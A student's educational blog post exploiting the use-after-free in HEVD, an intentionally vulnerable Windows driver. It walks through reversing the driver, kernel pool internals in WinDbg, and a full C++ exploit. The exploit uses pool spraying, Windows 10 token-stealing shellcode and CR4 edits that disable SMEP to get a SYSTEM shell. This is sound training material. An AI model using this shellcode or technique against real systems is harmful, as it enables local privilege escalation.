# HEVD: Use-After-Free (UAF) in the kernel pool!

---

- **I am **_still a student_**. If any errors are found, please let me know.**
- If you haven't read my blog about Trick-Or-Deal which is a HTB challenge, please do [here](https://github.com/00xAuto/Trick-Or-Deal---HTB) before you continue. I may not be explaining everything in "enough" detail in thi blog.
- According to the driver, we will be allocating memory in the pool. More on that later in this blog.
- **I will not be going into how to setup the environment, since there are countless other resources that help you do that. I will be jumping directly into reversing the driver**
- We will need to **disable SMEP** from windbg, _**the shellcode here will not bypass SMEP**_. I will be avoiding the bypass for now, later on we will see how other methods can be used to completely avoid the encounter of SMEP.
- Some useful resources will be provided here or at the end.

[Blackhat Windows Heap‐Backed Pool](https://i.blackhat.com/USA21/Wednesday-Handouts/us-21-Windows-Heap-Backed-Pool-The-Good-The-Bad-And-The-Encoded.pdf) 

[Scoop the pool!](https://www.sstic.org/media/SSTIC2020/SSTIC-actes/pool_overflow_exploitation_since_windows_10_19h1/SSTIC2020-Article-pool_overflow_exploitation_since_windows_10_19h1-bayet_fariello.pdf)

----

## 0x00. Background

A UAF vulnerabiliy is when the object allocated is freed but the application or driver continues to reference it. If so, the object will still hold a pointer (Also known as **Dangling pointers**) to where it was pointing, leading to a call for another unintended use (like allocating shellcode). An example can be when you are allocating a chunck in the User-Mode heap using `malloc()` for instance, and then you free it using `free()` without deleting the pointer/Variable or nulling it. This here is the vulnerability.

Here is an visual representation of the UAF from MITRE : [MITRE UAF](https://cwe.mitre.org/data/definitions/416.html)

<img width="1053" height="658" alt="image" src="https://github.com/user-attachments/assets/76aef867-787c-48d0-86ba-78c2dc221581" />

But in this blog, we will not be talking about the User-Mode heap. We will be talking about the Windows kernel heap, which is known as the Kernel Pool.


----

## 0x01. Analysing the driver

Opening up IDA with the driver, I will navigate to the `IrpDeviceIoCtlHandler` function :

<img width="436" height="569" alt="image" src="https://github.com/user-attachments/assets/b1010c5f-1725-466a-9513-a570091a2da5" />

Scrolling down, we will see a `case 0x222013u`, this is what we will be dealing with.


<img width="956" height="685" alt="image" src="https://github.com/user-attachments/assets/f875f06c-924b-42b4-994e-1e4c929439be" />


Here is what it looks like. Lets look at the  `AllocateUafObjectNonPagedPoolIoctlHandler` :

<img width="1019" height="658" alt="image" src="https://github.com/user-attachments/assets/45af06d1-7169-4721-b324-68833b9e9c5d" />

We will go ahead and press on `AllocateUaFObjectNonPagedPool();` :

<img width="915" height="159" alt="image" src="https://github.com/user-attachments/assets/1336bc3d-0e3e-4765-9057-651c993cb2d3" />

Now, we should see a function that has everything we need :

<img width="1195" height="672" alt="image" src="https://github.com/user-attachments/assets/5cdc8773-41a9-467c-b991-bce1a73a5c05" />

Let's now hit the breaks explain more about the kernel pool.

There are 2 main type of kernel pool allocations. Paged and NonPaged.

- Paged Pool : A region of virtual memory used by the operating system kernel and device drivers that can be moved (paged) between physical RAM and the disk's page file when not actively needed.
- Non-Paged Pool : A region of Memory that is strictly remain in RAM at all times, and can't be paged out or "swapped".

Microsoft has a documented struct all about POOL_TYPES, found [here](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ne-wdm-_pool_type)

<img width="686" height="555" alt="image" src="https://github.com/user-attachments/assets/7ea63f20-a7f0-4f26-8179-42865924132b" />

If we look closely, There is indeed 2 main types being mostly used (look at the prefixes).

Now that you have a very rough idea about what actually is the pool, let's now comeback to the method found called `PoolWithTag`, which uses an API called : `ExAllocatePoolWithTag`. IDA actually tells us what the parameters are here :

<img width="1173" height="295" alt="image" src="https://github.com/user-attachments/assets/b77d95f7-f25f-4d21-b0b0-adeb44cae22f" />

---

[ExAllocatePoolWithTag](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-exallocatepoolwithtag) takes 3 parameters. Pool Type, which is supposed to be one of the POOL_TYPES headers above, shown here :

<img width="850" height="404" alt="image" src="https://github.com/user-attachments/assets/ee3f7a53-de88-4ffe-9c1e-c51fbde558ae" />

And if we look at the line that uses the API, We see that it's using `NonPagedPool` : 

` PoolWithTag = (const void **)ExAllocatePoolWithTag(PoolType: NonPagedPool, NumberOfBytes: 0x60u, Tag: 0x6B636148u);`

Moving on, the second parameter called 'NumberOfBytes' is bascially how big is the chunk of memory allocated, which if we look at the line above, is 0x60 bytes, or 96 bytes.

For the final parameter, We see the "Tag". 

Let's expand on this. Microsoft says the following :

**The pool tag to use for the allocated memory. Specify the pool tag as a non-zero character literal of one to four characters delimited by single quotation marks (for example, 'Tag1'). The string is usually specified in reverse order (for example, '1gaT'). Each ASCII character in the tag must be a value in the range 0x20 (space) to 0x7E (tilde). Each allocation code path should use a unique pool tag to help debuggers and verifiers identify the code path.
**

Basically, this is the "name" or "identifier" of the chunk of memory allocated that is hardcoded. In our case, 0x6B636148 stored in little-endian reads as bytes 48 61 63 6B, which is 'Hack'.

To convert it in IDA, you should first see this :

<img width="1202" height="637" alt="image" src="https://github.com/user-attachments/assets/cac4639b-fd6c-4138-bbfc-f80f622f5f96" />

The hex value in the end is the "pool tag", and to ASCII through IDA, you need to right click the hex, and choose 'char' :

<img width="413" height="503" alt="image" src="https://github.com/user-attachments/assets/1e4c91f9-8331-440d-8daa-cc29af307ab4" />

And then we should see 'kcaH' :

<img width="639" height="229" alt="image" src="https://github.com/user-attachments/assets/6a9f867f-604f-4dd3-b391-0d0d124bccf9" />

Let's now look more into the windows pool internals and how it looks with windbg.

## 0x02. Visual look into the windows pool

First, if we want to see a basic view of the pool memory (Including pagedPool and NonPaged), we will need to look into this command : `!vm 1`.

This will give us a detailed summary of system page usage as shown below :

<img width="794" height="562" alt="image" src="https://github.com/user-attachments/assets/80c60a7f-0d12-4f8b-8c74-17885914d8f3" />

Here, '211'  represents the current available memory in the system, while 844 KB shows the total committed memory, meaning memory that has been allocated and is in use. This helps in analyzing memory consumption and potential allocation issues in kernel debugging.

For a more detailed view, try `!vm 2`.

Let's dive a little deeper.

For `ExAllocatePool..`, There are alot of alternatives, where each is used for something very specific. You can take a look at this is more detail by running `x nt!ExAllocate*`, which will show you all the Windows APIs that can be possibly used to allocate a chunk in the pool.

<img width="911" height="483" alt="image" src="https://github.com/user-attachments/assets/9abace46-303c-4bf3-92f9-bbdc32115de2" />

Now, Almost all of these function highlighted (if not all of them) only take 3 parameters, which is the size of the chunk, Pool type, and the 4 (max) letter tag.

With the being said, each parameter has a register that holds that data, let's look more into that.

The registers are : rcx, rdx, r8.

Before we do anything, let's just hit a breakpoint at the allocate function and then inspect everything from there.

First, after running `x nt!ExAllocate*`, then choose the function you want to hit a breakpoint at. For my case, I will be moving on with `ExAllocatePoolWithTag` since it's the function being used in HEVD.sys. Grab the address written behind the function name and run `bp <address>` to hit a breakpoint at the address :

<img width="846" height="364" alt="image" src="https://github.com/user-attachments/assets/7fed99e6-88d2-4797-9874-cfc288ae06cb" />

Now, let's inspect each register and move further using `r rcx, rdx, r8` :

<img width="555" height="151" alt="image" src="https://github.com/user-attachments/assets/3118d2f9-c66b-49ba-b0c3-601f301145c9" />

- RCX : is the register that holds the PoolType value (Found [here](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ne-wdm-_pool_type)), where 0x200 represents the option "NonPagedPoolNx", where 'Nx' represents No-Execute.
    - Note: the 0x200 / NonPagedPoolNx seen here is from a separate system allocation used as an example. HEVD’s driver specifically calls NonPagedPool (value 0x0), which is executable, this is intentional and part of what makes the exploit possible.
- RDX : holds the size of the pool chunk in hex, which in our case is 0x270 bytes (from windbg).
- r8  : holds the tag value we talked about earlier, which needs to be converted to ASCII to see what is says. Converting "0x6e706657" to ASCII, gives : `npfW` which is actually : Wfpn. Which is the Windows Filtering Platform.

Now that we have a better idea about what is happening in the low level, let's jump to the return address, where rax will hold all the data we need to look into all pools.
- `pt` to jump
- `!pool @rax` to view all allocated pool chunks.

We will now go back the HEVD. (You can just restart the vicitm vm and proceed with what I will do.).

Load the driver normally now and redo the steps with the driver loaded :

<img width="1674" height="770" alt="image" src="https://github.com/user-attachments/assets/6d9bc016-14c9-466d-a55d-85e2bc98e639" />

Let's now run `!pool @rax` :

<img width="716" height="538" alt="image" src="https://github.com/user-attachments/assets/91a0e319-9441-4539-ad39-44cdea13a446" />


But this doesn't show our pool chunk, rather others. To specifically see more information about our (or atleast the allocated pool chunk we stopped at in the debugger) specific pool chunk, we will need to run this command `!pool @rax 2`. Which will show us the following :

<img width="698" height="95" alt="image" src="https://github.com/user-attachments/assets/c1f70c7f-cb96-4795-872d-3caeaafa23bb" />

We can see that we see that there is a pool tag, pool type and the size (which is shown in windbg as hex. Which is 128 bytes in decimal).

Now that we have covered some ground with the kernel pool, let's start developing the exploit.

# 0x03. Stepping in the adults pool

Before we start writing code, let's see where are we gonna allocate the chunks. If you haven't noticed by now, we have 2 options. We can allocate a Fake object, and a normal allocations, the function names being `AllocateUaFObjectNonPagedPool` (What i called normal allocation), and `AllocateFakeObjectNonPagedPoolIoctlHandler` Which also allocates chunks, but there is a major difference here.

Below is the fake object between lines 13 and 19 :

<img width="1034" height="191" alt="image" src="https://github.com/user-attachments/assets/7c167b5e-0e7e-4a9d-bb4d-a53b2dec30e1" />

We happens here is that, the driver preforms 5 consecutive 128-bit assignments, 16 bytes per iteration from the user supplied buffer (which is in our case the shellcode) into the newly created NonPagedPool chunk.

If we compare this with the AllocateUaFObjectNonPagedPool function, we can see that the original UAF object stores its callback pointer at offset 0x00, followed by a 0x54-byte buffer starting at offset 0x08.

This is particularly important because the fake object's data is copied starting at offset 0x00, rather than offset 0x08. Consequently, the first 8 bytes of the user-supplied buffer overwrite the location occupied by the original callback pointer.

The remaining assignments populate the subsequent offsets of the allocation, effectively replacing the original object's contents with user-controlled data. If the fake allocation reclaims the same pool address as the freed UAF object, the global pointer still references that address, but the callback field now contains the value supplied through the Fake IOCTL.

This is what makes the fake allocation useful in this UAF scenario since it allows us to control the contents of a reallocated pool chunk that is still referenced by the driver's dangling pointer.

Now that we got (almost) everything we want, let's start setting up our poc.

We start with out IOCTL codes, and we will be using 4 in this case, Allocation, freeing, using and Fake Allocation :

```cpp
#define IOCTL_UAF_ALLOC  0x222013
#define IOCTL_UAF_USE    0x222017
#define IOCTL_UAF_FREE   0x22201B
#define IOCTL_FAKE_ALLOC 0x22201F
```

Then, we will use the 'CreateFileA' API to create a handle to the driver and some error handling :

```cpp
    HANDLE hDev = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
        GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device\n");
        return 1;
    }
```

You can find more info about this api [here](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilea) incase it's your first time using it.

Then, we will setup our UAF setup, which should consist of the Allocation and freeing :

```
    DeviceIoControl(hDev, IOCTL_UAF_ALLOC, 0, 0, 0, 0, &br, 0);

    DeviceIoControl(hDev, IOCTL_UAF_FREE,  0, 0, 0, 0, &br, 0);
```

Let's stop here and take a look at our code just as a checkpoint :

```cpp
#include <windows.h>
#include <stdio.h>
#include <stdint.h>

#define IOCTL_UAF_ALLOC  0x222013
#define IOCTL_UAF_USE    0x222017
#define IOCTL_UAF_FREE   0x22201B
#define IOCTL_FAKE_ALLOC 0x22201F

int main() {
    HANDLE hDev = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
        GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);

    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device\n");
        return 1;
    }

    DWORD br;

    DeviceIoControl(hDev, IOCTL_UAF_ALLOC, 0, 0, 0, 0, &br, 0);

    DeviceIoControl(hDev, IOCTL_UAF_FREE,  0, 0, 0, 0, &br, 0);
}
```

The shellcode I will be using for my case is the token stealing shellcode for Windows 10 22H2 (build 19045).

From here, we can now include our shellcode (before the Allocation and free) and then allocate memory for it using VirtualAlloc :

```cpp
  // Shellcode
	uint8_t sc[] = {
		0x65,0x48,0x8B,0x04,0x25,0x88,0x01,0x00,0x00,  // mov rax, gs:[188h]
		0x48,0x8B,0x80,0x20,0x02,0x00,0x00,             // mov rax, [rax+220h]
		0x48,0x89,0xC1,                                  // mov rcx, rax
		// loop:
		0x48,0x8B,0x80,0x48,0x04,0x00,0x00,             // mov rax, [rax+448h]
		0x48,0x2D,0x48,0x04,0x00,0x00,                  // sub rax, 448h
		0x48,0x83,0xB8,0x40,0x04,0x00,0x00,0x04,        // cmp [rax+440h], 4
		0x75,0xE9,                                       // jne loop  ← FIXED
		0x48,0x8B,0x90,0xB8,0x04,0x00,0x00,             // mov rdx, [rax+4b8h]
		0x48,0x89,0x91,0xB8,0x04,0x00,0x00,             // mov [rcx+4b8h], rdx
		0x48,0x31,0xC0,                                  // xor rax, rax
		0xC3                                             // ret
	};

    LPVOID rwx = VirtualAlloc(NULL, sizeof(sc),
                    MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(rwx, sc, sizeof(sc));
    printf("[+] shellcode @ %p\n", rwx);
```

Here is where it gets interesting. as of now, our code looks like this :

```cpp
#include <windows.h>
#include <stdio.h>
#include <stdint.h>

#define IOCTL_UAF_ALLOC  0x222013
#define IOCTL_UAF_USE    0x222017
#define IOCTL_UAF_FREE   0x22201B
#define IOCTL_FAKE_ALLOC 0x22201F

int main() {
    HANDLE hDev = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
        GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);

    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device\n");
        return 1;
    }
  // Shellcode
	uint8_t sc[] = {
		0x65,0x48,0x8B,0x04,0x25,0x88,0x01,0x00,0x00,  // mov rax, gs:[188h]
		0x48,0x8B,0x80,0x20,0x02,0x00,0x00,             // mov rax, [rax+220h]
		0x48,0x89,0xC1,                                  // mov rcx, rax
		// loop:
		0x48,0x8B,0x80,0x48,0x04,0x00,0x00,             // mov rax, [rax+448h]
		0x48,0x2D,0x48,0x04,0x00,0x00,                  // sub rax, 448h
		0x48,0x83,0xB8,0x40,0x04,0x00,0x00,0x04,        // cmp [rax+440h], 4
		0x75,0xE9,                                       // jne loop  ← FIXED
		0x48,0x8B,0x90,0xB8,0x04,0x00,0x00,             // mov rdx, [rax+4b8h]
		0x48,0x89,0x91,0xB8,0x04,0x00,0x00,             // mov [rcx+4b8h], rdx
		0x48,0x31,0xC0,                                  // xor rax, rax
		0xC3                                             // ret
	};

    LPVOID rwx = VirtualAlloc(NULL, sizeof(sc),
                    MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(rwx, sc, sizeof(sc));
    printf("[+] shellcode @ %p\n", rwx);
    DWORD br;

    DeviceIoControl(hDev, IOCTL_UAF_ALLOC, 0, 0, 0, 0, &br, 0);

    DeviceIoControl(hDev, IOCTL_UAF_FREE,  0, 0, 0, 0, &br, 0);
}
```

Now, to get our shellcode executed, we first need to allocate executable memory in user mode and place our shellcode there. However, we need a way to make the kernel reference the address of our shellcode through the freed object's callback pointer.

For this purpose, we use pool spraying.

The idea is to free the original UAF allocation and subsequently request multiple fake objects of a compatible allocation size through the Fake IOCTL. Each fake object contains the address of our shellcode in its first eight bytes, which corresponds to the callback field's offset in the original UAF object.

The objective is to reclaim the original allocation's address with one of these fake objects. Since the driver's global pointer still references the original address, successfully reclaiming that address means that the subsequent callback invocation will read our controlled value instead of the original callback.

This becomes particularly interesting on modern Windows versions because, starting with Windows 10 19H1, the kernel pool allocator uses the Segment Heap architecture. Unlike the legacy pool allocator, the Segment Heap introduces additional allocation mechanisms, such as the Low Fragmentation Heap (LFH) and Variable Size (VS) allocator. Consequently, pool reuse is influenced by the allocation backend, size class, and allocator state, making predictable memory reclamation more challenging.

So the way it will look like is basically a simple for loop with DeviceIoControl having our shellcode as input. After the loop finishes, we will then "USE" the object and hope that we get a system shell. The bigger the range, the higher the chances.

Let's create pointer to the shellcode first : 

```cpp
    uint8_t fake[0x5C] = {0};
    *(uint64_t*)fake = (uint64_t)rwx;
```

Now, this should look something like this :

```cpp
    uint8_t fake[0x5C] = {0};
    *(uint64_t*)fake = (uint64_t)rwx;

    for (int i = 0; i < 2000; i++)
        DeviceIoControl(hDev, IOCTL_FAKE_ALLOC, fake, sizeof(fake), 0, 0, &br, 0);

    DeviceIoControl(hDev, IOCTL_UAF_USE, 0, 0, 0, 0, &br, 0);
    // Then we add our beautiful system command
    system("cmd.exe");
```

This is our final form :

```cpp
#include <windows.h>
#include <stdio.h>
#include <stdint.h>

#define IOCTL_UAF_ALLOC  0x222013
#define IOCTL_UAF_USE    0x222017
#define IOCTL_UAF_FREE   0x22201B
#define IOCTL_FAKE_ALLOC 0x22201F

int main() {
    HANDLE hDev = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
        GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);

    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device\n");
        return 1;
    }

	uint8_t sc[] = {
		0x65,0x48,0x8B,0x04,0x25,0x88,0x01,0x00,0x00,  // mov rax, gs:[188h]
		0x48,0x8B,0x80,0x20,0x02,0x00,0x00,             // mov rax, [rax+220h]
		0x48,0x89,0xC1,                                  // mov rcx, rax
		// loop:
		0x48,0x8B,0x80,0x48,0x04,0x00,0x00,             // mov rax, [rax+448h]
		0x48,0x2D,0x48,0x04,0x00,0x00,                  // sub rax, 448h
		0x48,0x83,0xB8,0x40,0x04,0x00,0x00,0x04,        // cmp [rax+440h], 4
		0x75,0xE9,                                       // jne loop  ← FIXED
		0x48,0x8B,0x90,0xB8,0x04,0x00,0x00,             // mov rdx, [rax+4b8h]
		0x48,0x89,0x91,0xB8,0x04,0x00,0x00,             // mov [rcx+4b8h], rdx
		0x48,0x31,0xC0,                                  // xor rax, rax
		0xC3                                             // ret
	};

    LPVOID rwx = VirtualAlloc(NULL, sizeof(sc),
                    MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(rwx, sc, sizeof(sc));
    printf("[+] shellcode @ %p\n", rwx);

    DWORD br;

    DeviceIoControl(hDev, IOCTL_UAF_ALLOC, 0, 0, 0, 0, &br, 0);

    DeviceIoControl(hDev, IOCTL_UAF_FREE,  0, 0, 0, 0, &br, 0);

    uint8_t fake[0x5C] = {0};
    *(uint64_t*)fake = (uint64_t)rwx;

    for (int i = 0; i < 2000; i++)
        DeviceIoControl(hDev, IOCTL_FAKE_ALLOC, fake, sizeof(fake), 0, 0, &br, 0);

    DeviceIoControl(hDev, IOCTL_UAF_USE, 0, 0, 0, 0, &br, 0);

    printf("[+] token stolen\n");
    system("whoami");
    system("cmd.exe");

    VirtualFree(rwx, 0, MEM_RELEASE);
    CloseHandle(hDev);
    return 0;
}
```

From here, let's disable SMEP (make sure it's the 21st bit) :

```
kd> r cr4
cr4=0000000000b50ef8
kd> .formats cr4
Evaluate expression:
  Hex:     00000000`00b50ef8
  Decimal: 11865848
  Decimal (unsigned) : 11865848
  Octal:   0000000000000055207370
  Binary:  00000000 00000000 00000000 00000000 00000000 10110101 00001110 11111000
  Chars:   ........
  Time:    Mon May 18 12:04:08 1970
  Float:   low 1.66276e-038 high 0
  Double:  5.86251e-317
kd> ?0y0000000000000000000000000000000000000000101001010000111011111000
Evaluate expression: 10817272 = 00000000`00a50ef8
kd> r cr4=a50ef8
kd> g
```

<img width="831" height="367" alt="image" src="https://github.com/user-attachments/assets/d8c13bb5-5da4-48b0-b8e2-8e458ab60c69" />


Then, we compile our code and hope for a system shell.

<img width="786" height="760" alt="image" src="https://github.com/user-attachments/assets/2922cdfa-7066-424e-b748-34220e34eead" />

I missed the first run, the second run got me a system shell. That it basically.

Thank you for reading. If you have any issues with it or comments please do let me know, I am not perfect.

Have a great time!
